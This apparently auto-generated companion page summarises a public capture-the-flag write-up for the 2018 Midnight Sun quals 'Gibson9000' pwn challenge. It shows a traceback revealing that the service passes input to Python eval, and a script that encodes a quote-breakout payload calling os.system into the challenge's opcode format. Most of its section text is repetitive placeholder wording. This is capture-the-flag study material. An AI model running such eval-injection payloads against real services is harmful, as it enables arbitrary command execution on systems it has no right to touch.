# Gibson9000 - Pwn (100 + 0), 15 solves

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-63FF1849741D4219`
> Repository: p4-team/ctf
> Original path: 2018-04-14-midnight-quals/gibson/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-14-midnight-quals/gibson/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018 04 14 Midnight Quals
**Difficulty:** 

## Description

Public 2018 04 14 midnight quals write-up for Gibson9000 - Pwn (100 + 0), 15 solves.

## Concept

Public 2018 04 14 midnight quals write-up for Gibson9000 - Pwn (100 + 0), 15 solves.

## Objective

Reproduce the documented solution for Gibson9000 - Pwn (100 + 0), 15 solves and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
Input your calculatory opcodez: *7*6X0
Result:
Traceback (most recent call last):
  File "/home/ctf/chal.py", line 129, in 
    dostep()
  File "/home/ctf/chal.py", line 104, in dostep
    print eval('"' + s + '"')
  File "", line 1
    "
    ^
SyntaxError: EOL while scanning string literal

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```python
import sys

def build_char(c):
    c = ord(c)
    s = ""
    while c >= 7:
        s += "*7"
        s += "M0" * 7
        c -= 7
    s += "*%d" % c
    s += "M0" * 7
    s += "+1"
    s += "M0" * 7
    return s

total = ""
for c in '''"+__import__("os").system("%s")#''' % sys.argv[1]:
    total += build_char(c)
print total + "X0"
```

## Source

- Repository: `p4-team/ctf`
- Path: `2018-04-14-midnight-quals/gibson/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-04-14-midnight-quals/gibson/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
